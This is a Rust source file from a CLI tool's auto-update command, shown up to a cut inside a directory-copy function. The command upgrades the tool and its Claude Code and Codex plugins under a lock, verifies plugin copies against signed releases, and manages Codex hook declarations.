//! `actual update --auto`: bring actual and the Actual plugin to their latest
//! releases with no one there to ask, as a plugin's SessionStart hook and a
//! terminal command's update notice start it.
//!
//! In order, under one lock: actual itself, when the registry has a newer
//! release (what `actual self-update --yes` does); the plugin in Claude Code
//! and Codex, at most once a day each; then Codex's hooks. Codex keys its
//! trust in a hook by the file, event and position the hook is declared at, and
//! every plugin upgrade moves the plugin's directory, which asks for trust
//! again. So the plugin no longer declares its Codex hooks: actual copies the
//! installed plugin to `<config dir>/codex-plugin/<version>`, points
//! `codex-plugin/current` at it, and declares the hooks once in
//! `$CODEX_HOME/hooks.json`, calling the scripts through `current`.
//!
//! It never refuses with an error: what it can't do (under CI, inside a
//! command actual started, as root, with update checks off, offline) is said
//! on stderr, and it exits 0 with nothing on stdout. `actual plugin update`
//! does the Codex step too, which is how a new Codex install gets its hooks.

use std::ffi::OsString;
use std::io::{ErrorKind, Write};
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::{Duration, SystemTime};

use chrono::{DateTime, Utc};
use serde_json::{Map, Value};

use crate::cli::args::{PluginAgent, UpdateArgs};
use crate::cli::commands::plugin_update::{self, Installed};
use crate::config::types::Config;
use crate::error::ActualError;
use crate::plugin_verify::{self, Outcome, MARKER};
use crate::update_check::{self, CURRENT_VERSION};

const LOCK_FILENAME: &str = "auto-update.lock";
/// What the run holding the lock is doing, in a few words, for a command
/// waiting on it (`actual plugin update`) to show. Beside the lock, and gone
/// once the run ends.
const STATUS_FILENAME: &str = "auto-update.status";
/// What a waiting command shows when the run holding the lock didn't say.
const UNKNOWN_STEP: &str = "running an actual update";
/// How often a waiting command says it is still waiting.
const PROGRESS_EVERY: Duration = Duration::from_secs(10);
/// The copies of the Codex plugin, under the config directory.
const COPIES: &str = "codex-plugin";
const CURRENT: &str = "current";
/// The file that marks a directory in Codex's cache as actual's copy for
/// threads still running a removed version, not a version Codex installed.
const BRIDGE_MARK: &str = ".actual-bridge";
/// Where Codex keeps each installed version of the plugin, under
/// `$CODEX_HOME`.
const CODEX_CACHE: &str = "plugins/cache/actual-ai/actual";
/// The plugin's Codex hooks, in `hooks.json`'s shape, with [`PLACEHOLDER`]
/// for the absolute path of `codex-plugin/current`.
const TEMPLATE: &str = "hooks/codex-user-hooks.json";
const PLACEHOLDER: &str = "${ACTUAL_CODEX_PLUGIN}";
/// How long a copy that is no longer current is kept, for the Codex threads
/// still running its scripts.
const KEEP: Duration = Duration::from_secs(24 * 3600);
/// A failed upgrade is recorded this long before it happened, so the next try
/// comes an hour later, not a day ([`claim`] waits a day from the stamp).
const RETRY_AFTER_FAILURE: chrono::TimeDelta = chrono::TimeDelta::hours(23);
/// When Codex's plugin was last checked against its release, apart from the
/// day's marketplace upgrade, so a retry doesn't upgrade again.
const VERIFY_STAMP: &str = "plugin-verify-codex.stamp";

/// What `actual update --auto` reads from the machine it runs on.
struct Context {
    /// The config directory, where the lock, stamps and copies live.
    dir: PathBuf,
    /// The `PATH` the agents' commands are found on.
    path: OsString,
    /// Codex's home: `$CODEX_HOME`, else `~/.codex`.
    codex_home: Option<PathBuf>,
    config: Option<Config>,
    in_ci: bool,
    in_subprocess: bool,
    root: bool,
    now: DateTime<Utc>,
    /// The latest release, looked up when the CLI step asks.
    latest: fn(&Context) -> Option<String>,
    /// Upgrade actual to the latest release found:
    /// [`crate::cli::commands::self_update::auto`].
    upgrade: fn(&str) -> Result<(), ActualError>,
    /// Where plugin releases are downloaded from, to check an update.
    releases: String,
}

pub fn exec(args: &UpdateArgs) -> Result<(), ActualError> {
    let mut err = std::io::stderr();
    let Ok(dir) = crate::config::paths::config_dir() else {
        let _ = writeln!(err, "actual update: couldn't find the config directory.");
        return Ok(());
    };
    if let Some(budget) = args.budget {
        let child = std::env::current_exe()
            .ok()
            .and_then(|exe| spawn(&exe, &dir, args.agent));
        wait(child, Duration::from_secs(budget));
        return Ok(());
    }
    let context = Context {
        root: is_root(&dir),
        path: std::env::var_os("PATH").unwrap_or_default(),
        codex_home: codex_home(),
        config: crate::config::paths::load().ok(),
        in_ci: update_check::env_is_set("CI"),
        in_subprocess: update_check::env_is_set(crate::runner::subprocess::SUBPROCESS_MARKER_ENV),
        now: Utc::now(),
        latest: look_up_latest,
        upgrade: crate::cli::commands::self_update::auto,
        releases: plugin_verify::releases_url(),
        dir,
    };
    run(&context, args.agent, &mut err);
    Ok(())
}

/// The latest release, from the cache or the registry.
fn look_up_latest(context: &Context) -> Option<String> {
    update_check::fresh_latest(
        context.config.as_ref(),
        &update_check::registry_url(),
        update_check::cache_path().as_deref(),
        context.now,
    )
}

/// For a plugin released before `update --auto`, which never runs it: its
/// session-start brief (`rules brief --claude-session-start` or
/// `--codex-session-start`) and its ADR refresh (`adr refresh`, which Claude
/// Code's preflight runs) start a detached `actual update --auto` for its
/// agent, unless that agent's plugin step already ran today. A plugin that
/// reports its version runs `update --auto` itself, so it starts nothing.
pub fn for_older_plugins(command: &crate::cli::args::Command) {
    use crate::cli::args::{AdrAction, Command, RulesAction};
    let codex_host = std::env::var_os(crate::cli::commands::hook_host::HOOK_HOST_ENV).as_deref()
        == Some("codex".as_ref());
    let agent = match command {
        Command::Rules(rules) => match &rules.action {
            RulesAction::Brief(args) if args.claude_session_start => PluginAgent::Claude,
            RulesAction::Brief(args) if args.codex_session_start => PluginAgent::Codex,
            _ => return,
        },
        Command::Adr(adr) if matches!(adr.action, AdrAction::Refresh(_)) && codex_host => {
            PluginAgent::Codex
        }
        Command::Adr(adr) if matches!(adr.action, AdrAction::Refresh(_)) => PluginAgent::Claude,
        _ => return,
    };
    // A run with its own config directory, as in tests, or under CI or a
    // command actual started, starts nothing.
    if ["ACTUAL_CONFIG", "ACTUAL_CONFIG_DIR", "CI"]
        .into_iter()
        .chain([crate::version_gate::PLUGIN_VERSION_ENV])
        .chain([crate::runner::subprocess::SUBPROCESS_MARKER_ENV])
        .any(update_check::env_is_set)
    {
        return;
    }
    start_unless_done_today(
        std::env::current_exe().ok(),
        crate::config::paths::config_dir().ok(),
        agent,
        Utc::now(),
    );
}

/// Start `update --auto --agent <agent>` unless its plugin step ran within
/// the day: one file read on the hook's path, and no process at all.
fn start_unless_done_today(
    exe: Option<PathBuf>,
    dir: Option<PathBuf>,
    agent: PluginAgent,
    now: DateTime<Utc>,
) {
    let (Some(exe), Some(dir)) = (exe, dir) else {
        return;
    };
    if !update_check::within_a_day(stamped(&dir, &stamp(agent)), now) {
        spawn(&exe, &dir, Some(agent));
    }
}

/// Start `actual update --auto [--agent X]` as a detached child that outlives
/// this process, with null stdio, in its own process group, from the config
/// directory. `None` when it couldn't start.
pub(crate) fn spawn(
    exe: &Path,
    dir: &Path,
    agent: Option<PluginAgent>,
) -> Option<std::process::Child> {
    std::fs::create_dir_all(dir).ok()?;
    let mut child = std::process::Command::new(exe);
    child.args(["update", "--auto"]);
    if let Some(agent) = agent {
        child.args(["--agent", plugin_update::agent_name(agent)]);
    }
    child
        .current_dir(dir)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());
    #[cfg(unix)]
    std::os::unix::process::CommandExt::process_group(&mut child, 0);
    child.spawn().ok()
}

/// Wait up to `budget` for `child` to finish, then leave it running.
fn wait(child: Option<std::process::Child>, budget: Duration) {
    let Some(mut child) = child else {
        return;
    };
    // 50 ms tries; `any` stops at the first one that finds it finished.
    let _ = (0..budget.as_millis() / 50).any(|_| {
        let done = matches!(child.try_wait(), Ok(Some(_)));
        std::thread::sleep(Duration::from_millis(if done { 0 } else { 50 }));
        done
    });
}

pub(crate) fn codex_home() -> Option<PathBuf> {
    std::env::var_os("CODEX_HOME")
        .filter(|home| !home.is_empty())
        .map(PathBuf::from)
        .or_else(|| dirs::home_dir().map(|home| home.join(".codex")))
}

/// Whether this process runs as root: a file it creates is owned by user 0.
#[cfg(unix)]
fn is_root(dir: &Path) -> bool {
    use std::os::unix::fs::MetadataExt;
    std::fs::create_dir_all(dir).is_ok()
        && tempfile::tempfile_in(dir)
            .and_then(|file| file.metadata())
            .is_ok_and(|meta| meta.uid() == 0)
}

#[cfg(not(unix))]
fn is_root(_dir: &Path) -> bool {
    false
}

/// Why this run does nothing, if it doesn't.
fn refusal(context: &Context) -> Option<&'static str> {
    if context.in_ci {
        Some("actual update --auto doesn't run under CI.")
    } else if context.in_subprocess {
        Some("actual update --auto doesn't run inside a command actual started.")
    } else if context.root {
        Some("actual update --auto doesn't run as root. Run it as yourself.")
    } else if context
        .config
        .as_ref()
        .is_none_or(update_check::is_disabled)
    {
        Some("Automatic updates are off, because update checks are turned off.")
    } else {
        None
    }
}

fn run(context: &Context, agent: Option<PluginAgent>, err: &mut dyn Write) {
    if let Some(why) = refusal(context) {
        let _ = writeln!(err, "{why}");
        return;
    }
    let Some(_lock) = try_lock(&context.dir.join(LOCK_FILENAME)) else {
        let _ = writeln!(err, "Another actual update is already running.");
        return;
    };
    let _doing = Doing::start(&context.dir, "checking for a newer actual");
    // One try for each release, so a channel that doesn't have it yet isn't
    // asked again at every session start: the next is a day later, or an hour
    // after a try that failed, since npm's registry can take minutes to offer
    // a release it just published. A refused try (a copy no package manager
    // owns, say) leaves no stamp, so the session after it's fixed upgrades.
    let upgraded = (context.latest)(context)
        .filter(|latest| update_check::is_newer(latest, CURRENT_VERSION))
        .map(|latest| (format!("cli-{latest}.stamp"), latest))
        .filter(|(stamp, _)| claim(&context.dir, stamp, context.now))
        .is_some_and(|(stamp, latest)| {
            let result = (context.upgrade)(&latest);
            match &result {
                Ok(()) => {}
                Err(ActualError::SelfUpdateRefused { .. }) => {
                    let _ = std::fs::remove_file(context.dir.join(&stamp));
                }
                Err(_) => {
                    let retry = context.now - RETRY_AFTER_FAILURE;
                    let _ = crate::config::paths::write_secure(
                        &context.dir.join(&stamp),
                        retry.to_rfc3339().as_bytes(),
                    );
                }
            }
            report(result, err)
        });
    let setup = plugin_update::Setup {
        path: context.path.clone(),
        dir: context.dir.clone(),
        step_limit: plugin_update::AGENT_STEP_LIMIT,
        query_limit: plugin_update::QUERY_LIMIT,
        releases: context.releases.clone(),
    };
    let agents = agent.map_or(vec![PluginAgent::Claude, PluginAgent::Codex], |a| vec![a]);
    for agent in agents {
        // A new actual may need a newer plugin, so it doesn't wait for the
        // day to pass. Otherwise nothing is asked of the agent, so a session
        // start with nothing to do starts no other program.
        let due = claim(&context.dir, &stamp(agent), context.now) || upgraded;
        let (before, after) =
            match plugin_update::find(plugin_update::agent_name(agent), &context.path) {
                Some(bin) if due => {
                    let before = plugin_update::installed(&setup, agent, &bin);
                    let after = match &before {
                        Installed::No => Installed::No,
                        _ => match plugin_update::update_agent(&setup, agent, &bin) {
                            Ok(after) => {
                                let line = plugin_update::result_line(agent, &before, &after, None);
                                let _ = writeln!(err, "{line}");
                                after
                            }
                            Err(e) => {
                                report(Err(e), err);
                                before.clone()
                            }
                        },
                    };
                    if let (PluginAgent::Claude, Installed::Yes(version)) = (agent, &after) {
                        plugin_update::check_claude(&setup, &bin, version, context.now);
                    }
                    (before, after)
                }
                // Not due: Codex isn't asked, so this run only notices that
                // it removed the plugin, and never declares hooks a plugin
                // turned off would get back, or retries a check that
                // couldn't run.
                _ => match context.codex_home.as_deref().map(cached_codex_plugin) {
                    Some(Installed::No) => (Installed::No, Installed::No),
                    Some(Installed::Yes(version))
                        if agent == PluginAgent::Codex
                            && plugin_verify::read(&context.dir, agent)
                                .is_some_and(|record| record.outcome.retries())
                            && claim(&context.dir, VERIFY_STAMP, context.now) =>
                    {
                        (Installed::Yes(version.clone()), Installed::Yes(version))
                    }
                    _ => continue,
                },
            };
        if agent == PluginAgent::Codex {
            doing(&context.dir, "declaring the Actual hooks in Codex");
            codex_step(
                &context.dir,
                context.codex_home.as_deref(),
                &context.releases,
                &before,
                &after,
                context.now,
                err,
            );
        }
    }
}

/// The Codex plugin version in Codex's cache, read without starting Codex:
/// the newest version directory there (not one of actual's bridges), or none
/// once Codex removed the plugin or `config.toml` turns it off.
fn cached_codex_plugin(codex_home: &Path) -> Installed {
    let turned_off = off_in_config(codex_home);
    let Ok(entries) = std::fs::read_dir(codex_home.join(CODEX_CACHE)) else {
        return Installed::No;
    };
    entries
        .flatten()
        .filter(|_| !turned_off)
        .filter(|entry| entry.file_type().is_ok_and(|kind| kind.is_dir()))
        .filter(|entry| !entry.path().join(BRIDGE_MARK).exists())
        .filter_map(|entry| semver::Version::parse(&entry.file_name().to_string_lossy()).ok())
        .max()
        .map_or(Installed::No, |version| Installed::Yes(version.to_string()))
}

/// Whether `config.toml` has `enabled = false` for the plugin.
fn off_in_config(codex_home: &Path) -> bool {
    std::fs::read_to_string(codex_home.join("config.toml"))
        .ok()
        .and_then(|text| text.parse::<toml::Table>().ok())
        .and_then(|config| {
            config
                .get("plugins")?
                .get(plugin_update::PLUGIN_ID)?
                .get("enabled")?
                .as_bool()
        })
        == Some(false)
}

/// Whether Codex still has the plugin, turned off in `config.toml`: not
/// removed since Actual turned it off. Actual's own bridges don't count.
pub(crate) fn kept_off(codex_home: &Path) -> bool {
    off_in_config(codex_home)
        && std::fs::read_dir(codex_home.join(CODEX_CACHE)).is_ok_and(|entries| {
            entries
                .flatten()
                .any(|entry| entry.path().is_dir() && !entry.path().join(BRIDGE_MARK).exists())
        })
}

fn stamp(agent: PluginAgent) -> String {
    format!("plugin-update-{}.stamp", plugin_update::agent_name(agent))
}

/// Print a step's failure, with its hint, and carry on. True when it
/// succeeded.
fn report(result: Result<(), ActualError>, err: &mut dyn Write) -> bool {
    let Err(e) = result else {
        return true;
    };
    let _ = writeln!(err, "{e}");
    if let Some(hint) = e.hint() {
        let _ = writeln!(err, "{hint}");
    }
    false
}

/// Take `lock_path`'s lock without waiting. `None` when another process
/// holds it or it can't be opened.
fn try_lock(lock_path: &Path) -> Option<std::fs::File> {
    std::fs::create_dir_all(lock_path.parent()?).ok()?;
    let file = std::fs::OpenOptions::new()
        .create(true)
        .write(true)
        .truncate(false)
        .open(lock_path)
        .ok()?;
    file.try_lock().ok()?;
    Some(file)
}

/// The lock `update --auto` holds, for `actual plugin update`. When another
/// run holds it, wait for it, saying what that run is doing and how long this
/// one has waited, for at most `bound`; then give up with an error that says
/// how to go on. `Ok(None)` when the lock can't be opened or its filesystem
/// can't lock, as before: the command goes on without it.
pub(crate) fn lock(
    dir: &Path,
    bound: Duration,
    err: &mut dyn Write,
) -> Result<Option<std::fs::File>, ActualError> {
    wait_for_lock(dir, bound, PROGRESS_EVERY, err)
}

fn wait_for_lock(
    dir: &Path,
    bound: Duration,
    every: Duration,
    err: &mut dyn Write,
) -> Result<Option<std::fs::File>, ActualError> {
    let Ok(file) = std::fs::create_dir_all(dir).and_then(|()| {
        std::fs::OpenOptions::new()
            .create(true)
            .write(true)
            .truncate(false)
            .open(dir.join(LOCK_FILENAME))
    }) else {
        return Ok(None);
    };
    // Wait only while another process holds the lock. A filesystem that
    // can't lock at all means going on without it, as before the wait had a
    // bound.
    let taken = |file: &std::fs::File| match file.try_lock() {
        Ok(()) => Some(true),
        Err(std::fs::TryLockError::WouldBlock) => Some(false),
        Err(std::fs::TryLockError::Error(_)) => None,
    };
    match taken(&file) {
        Some(true) => return Ok(Some(file)),
        None => return Ok(None),
        Some(false) => {}
    }
    let _ = writeln!(
        err,
        "Waiting for a background actual update to finish: it is {}.",
        current_step(dir)
    );
    let started = std::time::Instant::now();
    let mut next_report = every;
    loop {
        std::thread::sleep(Duration::from_millis(100).min(bound));
        match taken(&file) {
            Some(true) => return Ok(Some(file)),
            None => return Ok(None),
            Some(false) => {}
        }
        let waited = started.elapsed();
        if waited >= bound {
            return Err(ActualError::PluginUpdate {
                message: format!(
                    "Gave up after waiting {} for a background actual update, which is still {}.",
                    crate::child_limit::shown_elapsed(waited),
                    current_step(dir)
                ),
                hint: Some(format!(
                    "Run actual plugin update again once it finishes, or wait longer with --wait <SECONDS>. To stop background updates from starting, set {}=1 where your coding agent starts.",
                    update_check::OPT_OUT_ENV
                )),
                code: 1,
            });
        }
        if waited >= next_report {
            let _ = writeln!(
                err,
                "Still waiting after {}: the background update is {}.",
                crate::child_limit::shown_elapsed(waited),
                current_step(dir)
            );
            next_report += every;
        }
    }
}

/// Record what the run holding the lock is doing now, for a waiting command
/// to show. Best effort: a status that can't be written leaves the waiting
/// command saying less.
pub(crate) fn doing(dir: &Path, step: &str) {
    let _ = crate::config::paths::write_secure(&dir.join(STATUS_FILENAME), step.as_bytes());
}

/// What the run holding the lock last said it is doing.
fn current_step(dir: &Path) -> String {
    std::fs::read_to_string(dir.join(STATUS_FILENAME))
        .ok()
        .map(|text| text.trim().to_string())
        .filter(|text| !text.is_empty())
        .unwrap_or_else(|| UNKNOWN_STEP.to_string())
}

/// The status of a run that holds the lock: written when it starts, removed
/// when it ends, so a later wait never shows a finished run's step.
pub(crate) struct Doing(PathBuf);

impl Doing {
    pub(crate) fn start(dir: &Path, step: &str) -> Self {
        doing(dir, step);
        Self(dir.to_path_buf())
    }
}

impl Drop for Doing {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(self.0.join(STATUS_FILENAME));
    }
}

/// True once this run has recorded `stamp` at `now`. False when it was
/// recorded within a day of `now`, or can't be written. Called under the
/// lock.
fn claim(dir: &Path, stamp: &str, now: DateTime<Utc>) -> bool {
    !update_check::within_a_day(stamped(dir, stamp), now)
        && crate::config::paths::write_secure(&dir.join(stamp), now.to_rfc3339().as_bytes()).is_ok()
}

/// When `stamp` was last recorded.
fn stamped(dir: &Path, stamp: &str) -> Option<DateTime<Utc>> {
    std::fs::read_to_string(dir.join(stamp))
        .ok()
        .and_then(|text| DateTime::parse_from_rfc3339(text.trim()).ok())
        .map(|at| at.with_timezone(&Utc))
}

/// After Codex's plugin step: check the installed plugin against its
/// release, keep the hooks declared for the last checked copy, and record
/// the outcome, which it returns. Or remove the hooks once Codex no longer
/// has the plugin or has it turned off.
pub(crate) fn codex_step(
    dir: &Path,
    codex_home: Option<&Path>,
    releases: &str,
    before: &Installed,
    after: &Installed,
    now: DateTime<Utc>,
    err: &mut dyn Write,
) -> Option<Outcome> {
    let home = codex_home?;
    let result = match after {
        Installed::No => {
            // A plugin Actual turned off stays on record while it is still
            // off, so the person still hears why; one they removed or turned
            // off themselves doesn't.
            if !(plugin_verify::read(dir, PluginAgent::Codex).is_some_and(|r| r.turned_off)
                && kept_off(home))
            {
                plugin_verify::forget(dir, PluginAgent::Codex);
            }
            remove_codex_hooks(home).map(|()| None)
        }
        Installed::Yes(version) => {
            let old = before.version().filter(|old| old != version);
            codex_hooks(dir, home, releases, version, old, now.into()).map(|outcome| {
                // Codex loads the differing copy's skills and commands, so
                // the plugin goes off and actual's hooks go. A turn-off that
                // fails is still recorded as a mismatch, which fails the
                // update and is shown, with how to fix it.
                let turned_off = outcome == Outcome::Differs && {
                    if let Err(why) = remove_codex_hooks(home) {
                        let _ = writeln!(err, "Couldn't remove the Actual hooks from Codex: {why}");
                    }
                    turn_off(home)
                        .map_err(|why| {
                            let _ = writeln!(
                                err,
                                "Couldn't turn the Actual plugin off in Codex: {why}"
                            );
                        })
                        .is_ok()
                };
                remember_codex(dir, version, outcome, turned_off, now);
                Some(outcome)
            })
        }
        Installed::Unknown => Ok(None),
    };
    result.unwrap_or_else(|why| {
        let _ = writeln!(err, "Couldn't set up the Actual hooks for Codex: {why}");
        None
    })
}

/// Record Codex's outcome. A check that couldn't run is retried once an hour
/// later, then daily, so a network that blocks the download doesn't slow
/// every session start.
fn remember_codex(
    dir: &Path,
    version: &str,
    outcome: Outcome,
    turned_off: bool,
    now: DateTime<Utc>,
) {
    if outcome.retries() {
        let again = plugin_verify::read(dir, PluginAgent::Codex)
            .is_some_and(|r| r.installed == version && r.outcome.retries());
        let at = if again {
            now
        } else {
            now - RETRY_AFTER_FAILURE
        };
        let _ =
            crate::config::paths::write_secure(&dir.join(VERIFY_STAMP), at.to_rfc3339().as_bytes());
    }
    plugin_verify::remember(
        dir,
        PluginAgent::Codex,
        plugin_verify::Record {
            installed: version.to_string(),
            running: running_version(&dir.join(COPIES)),
            outcome,
            turned_off,
            ever_verified: false,
            at: now,
            shown_at: None,
            agent_told_at: None,
        },
    );
}

/// The plugin version whose hooks run: `current`'s copy's.
fn running_version(copies: &Path) -> Option<String> {
    let copy = copies.join(std::fs::read_link(copies.join(CURRENT)).ok()?);
    if let Ok(text) = std::fs::read_to_string(copy.join(MARKER)) {
        return serde_json::from_str::<Value>(&text)
            .ok()?
            .get("version")?
            .as_str()
            .map(str::to_string);
    }
    copy.file_name()
        .map(|name| name.to_string_lossy().into_owned())
}

/// Whether any copy was built from a checked release.
fn has_checked_copy(copies: &Path) -> bool {
    std::fs::read_dir(copies).is_ok_and(|entries| {
        entries
            .flatten()
            .any(|entry| entry.path().join(MARKER).is_file())
    })
}

/// The plugin copy Codex's hooks run, `<config dir>/codex-plugin/current`,
/// which `actual mcp` serves the skills of.
pub(crate) fn current_copy(config_dir: &Path) -> PathBuf {
    config_dir.join(COPIES).join(CURRENT)
}

/// For a machine whose Codex doesn't have the plugin: make the plugin copy
/// [`current_copy`] names from the latest signed release, so `actual mcp`
/// can serve its skills. Returns the version it got, or `None` when the copy
/// is already that release or newer. Leaves `current` as it was on any
/// failure.
pub(crate) fn skills_copy(
    dir: &Path,
    releases: &str,
    now: SystemTime,
) -> Result<Option<String>, String> {
    let why = |outcome: Outcome| match outcome {
        Outcome::Unchecked => format!("couldn't download it from {}", plugin_verify::HOSTS),
        Outcome::Intercepted => {
            "the connection to GitHub was intercepted, so its download couldn't be trusted"
                .to_string()
        }
        Outcome::UnknownKey => {
            "it's signed with a key this actual doesn't know; run \"actual self-update\""
                .to_string()
        }
        _ => "its release doesn't match what Actual signed".to_string(),
    };
    let version = plugin_verify::latest_version(releases).map_err(why)?;
    let copies = dir.join(COPIES);
    let newest = semver::Version::parse(&version).map_err(|e| e.to_string())?;
    let have = running_version(&copies)
        .and_then(|v| semver::Version::parse(v.split('+').next().unwrap_or_default()).ok());
    if have.is_some_and(|have| have >= newest) {
        return Ok(None);
    }
    let release = plugin_verify::fetch(releases, &version).map_err(why)?;
    let name = format!("{version}+{}", &release.sums_digest[..8]);
    let fill = |staging: &Path| plugin_verify::write_tree(&release, &version, staging);
    install_copy(&copies, &name, MARKER, fill, now).map_err(|e| e.to_string())?;
    Ok(Some(version))
}

/// The text that marks a hook command as actual's, wherever the config
/// directory is.
fn owned_suffix() -> String {
    format!("/{COPIES}/{CURRENT}")
}

/// Codex no longer has the plugin, or has it turned off: actual's entries
/// go. The copy stays, unused, for any thread still running its scripts.
fn remove_codex_hooks(codex_home: &Path) -> Result<(), String> {
    reconcile(&codex_home.join("hooks.json"), &Map::new())
}

/// Check the installed Codex plugin `version` against its release, build a
/// copy from the checked release, and point `current` at it. When the plugin
/// was just upgraded from `old`, whose hooks a running thread may still call,
/// fill Codex's removed directory for `old` with the copy ([`bridge`]). Then
/// declare the copy's hooks in `hooks.json`, or remove actual's entries there
/// while the plugin declares its own, so no hook runs twice.
///
/// A release that can't be checked, or doesn't check out, leaves `current`
/// and `hooks.json` as they were. A release that checks out while Codex's own
/// copy differs from it returns [`Outcome::Differs`] for [`codex_step`] to
/// turn the plugin off. A plain version
/// below 3.7.11, which carries no signature, is copied from Codex's cache
/// unchecked until a checked copy exists, and refused after that.
fn codex_hooks(
    dir: &Path,
    codex_home: &Path,
    releases: &str,
    version: &str,
    old: Option<&str>,
    now: SystemTime,
) -> Result<Outcome, String> {
    for v in std::iter::once(version).chain(old) {
        if semver::Version::parse(v).is_err() {
            return Err(format!("Codex reports plugin version {v:?}."));
        }
    }
    let cache = codex_home.join(CODEX_CACHE);
    let installed = cache.join(version);
    if !installed.join(".codex-plugin").is_dir() {
        return Err(format!("{} isn't there.", installed.display()));
    }
    let copies = dir.join(COPIES);
    let current = copies.join(CURRENT);
    let checked = if plugin_verify::unsigned(version) {
        if has_checked_copy(&copies) {
            Err(Outcome::Refused)
        } else {
            Ok(None)
        }
    } else {
        doing(
            dir,
            &format!("checking the Actual plugin {version} in Codex against its signed release"),
        );
        plugin_verify::fetch(releases, version).map(Some)
    };
    let (copy, outcome) = match checked {
        // Keep the last copy's hooks, and give threads still running `old`,
        // whose directory Codex just removed, that copy to run.
        Err(outcome) => {
            if let (Some(old), Ok(copy)) = (old, std::fs::canonicalize(&current)) {
                let gone = cache.join(old);
                if running_version(&copies).as_deref() == Some(old)
                    && std::fs::symlink_metadata(&gone).is_err()
                {
                    let _ = bridge(&copy, &gone);
                }
            }
            return Ok(outcome);
        }
        Ok(None) => {
            let fill = |staging: &Path| copy_tree(&installed, staging);
            let copy = install_copy(&copies, version, ".codex-plugin/plugin.json", fill, now)
                .map_err(|e| e.to_string())?;
            (copy, Outcome::Unsigned)
        }
        Ok(Some(release)) => {
            // A new name for each checked release, so nothing is replaced
            // under `current` while a hook runs from it.
            let name = format!("{version}+{}", &release.sums_digest[..8]);
            let fill = |staging: &Path| plugin_verify::write_tree(&release, version, staging);
            let copy =
                install_copy(&copies, &name, MARKER, fill, now).map_err(|e| e.to_string())?;
            (
                copy,
                plugin_verify::compare(&release.tree, &installed).outcome(),
            )
        }
    };
    if let Some(old) = old {
        let gone = cache.join(old);
        if std::fs::symlink_metadata(&gone).is_err() {
            let _ = bridge(&copy, &gone);
        }
    }
    // The caller turns the plugin off, and records whether that worked.
    if outcome == Outcome::Differs {
        return Ok(outcome);
    }
    // Under the home directory, never a shared one such as /tmp, where
    // another user could put scripts the hooks would run.
    let home = dirs::home_dir().unwrap_or_default();
    let marker = current
        .to_str()
        .filter(|path| !path.contains(['"', '`', '$', '\\']))
        .filter(|_| home.is_absolute() && current.starts_with(&home))
        .ok_or_else(|| format!("{} can't be written in a hook command: it must be under your home directory, with no quotes, $, ` or \\.", current.display()))?;
    let wanted = if declares_hooks(&copy) {
        Map::new()
    } else {
        template(&copy, marker)?
    };
    reconcile(&codex_home.join("hooks.json"), &wanted)?;
    Ok(outcome)
}

/// Turn the plugin off in Codex: `enabled = false` under
/// `[plugins."actual@actual-ai"]` in `config.toml`, through a symlink to the
/// file, keeping every other line and the file's permissions.
fn turn_off(codex_home: &Path) -> Result<(), String> {
    let path = codex_home.join("config.toml");
    let path = std::fs::canonicalize(&path).unwrap_or(path);
    let text = match std::fs::read_to_string(&path) {
        Ok(text) => text,
        Err(e) if e.kind() == ErrorKind::NotFound => String::new(),
        Err(e) => return Err(format!("couldn't read {}: {e}", path.display())),
    };
    let unusable = || format!("{} isn't valid TOML.", path.display());
    let mut config = text
        .parse::<toml_edit::DocumentMut>()
        .map_err(|_| unusable())?;
    let plugins = config.entry("plugins").or_insert_with(|| {
        let mut table = toml_edit::Table::new();
        table.set_implicit(true);
        toml_edit::Item::Table(table)
    });
    plugins
        .as_table_like_mut()
        .ok_or_else(unusable)?
        .entry(plugin_update::PLUGIN_ID)
        .or_insert(toml_edit::table())
        .as_table_like_mut()
        .ok_or_else(unusable)?
        .insert("enabled", toml_edit::value(false));
    write_text(&path, &config.to_string())
        .map_err(|e| format!("couldn't write {}: {e}", path.display()))
}

/// Fill Codex's removed directory `gone` with a copy of `copy`, marked as
/// actual's, so a thread still running the old plugin's hooks finds its
/// scripts there. A real directory, since Codex's app server refuses a
/// plugin root that is a symlink.
fn bridge(copy: &Path, gone: &Path) -> std::io::Result<()> {
    let mut staging = gone.as_os_str().to_owned();
    staging.push(format!(".tmp-{}", std::process::id()));
    let staging = PathBuf::from(staging);
    let _ = std::fs::remove_dir_all(&staging);
    copy_tree(copy, &staging)?;
    std::fs::write(staging.join(BRIDGE_MARK), "")?;
    std::fs::rename(&staging, gone)
}

/// Make `copies/<name>` with `fill` unless it already has `whole`, the file
/// a finished copy has, and refuse a copy with no Codex manifest. Then swap the `current` symlink to it, mark the copy
/// it replaces as retired now, and remove copies and leftovers untouched for
/// more than [`KEEP`]. Returns the copy.
fn install_copy(
    copies: &Path,
    name: &str,
    whole: &str,
    fill: impl FnOnce(&Path) -> std::io::Result<()>,
    now: SystemTime,
) -> std::io::Result<PathBuf> {
    std::fs::create_dir_all(copies)?;
    let version = name;
    let copy = copies.join(name);
    let pid = std::process::id();
    if !copy.join(whole).is_file() {
        let staging = copies.join(format!("{name}.tmp-{pid}"));
        let _ = std::fs::remove_dir_all(&staging);
        let filled = fill(&staging).and_then(|()| {
            if staging.join(".codex-plugin/plugin.json").is_file() {
                return Ok(());
            }
            Err(std::io::Error::other(format!(
                "the Actual plugin {name} has no .codex-plugin/plugin.json."
            )))
        });
        if let Err(e) = filled {
            let _ = std::fs::remove_dir_all(&staging);
            return Err(e);
        }
        let _ = std::fs::remove_dir_all(&copy);
        std::fs::rename(&staging, &copy)?;
    }
    let current = copies.join(CURRENT);
    let previous = std::fs::read_link(&current).ok();
    if previous.as_deref() != Some(Path::new(version)) {
        let link = copies.join(format!("{CURRENT}.tmp-{pid}"));
        let _ = std::fs::remove_file(&link);
        symlink(Path::new(version), &link)?;
        std::fs::rename(&link, &current)?;
        if let Some(previous) = previous {
            let _ = std::fs::File::open(copies.join(previous)).and_then(|f| f.set_modified(now));
        }
    }
    for entry in std::fs::read_dir(copies)?.flatten() {
        let name = entry.file_name();
        let retired = std::fs::symlink_metadata(entry.path())
            .and_then(|meta| meta.modified())
            .is_ok_and(|at| now.duration_since(at).unwrap_or_default() > KEEP);
        if retired && name != CURRENT && name != version {
            let _ = std::fs::remove_dir_all(entry.path());
        }
    }
    Ok(copy)
}

/// Copy a directory tree, leaving out `.git` and the mark of a checked copy,
/// which only a copy built from the release carries.
fn copy_tree(from: &Path, to: &Path) -> std::io::Result<()> {
    std::fs::create_dir(to)?;
    for entry in std::fs::read_dir(from)? {
        let entry = entry?;
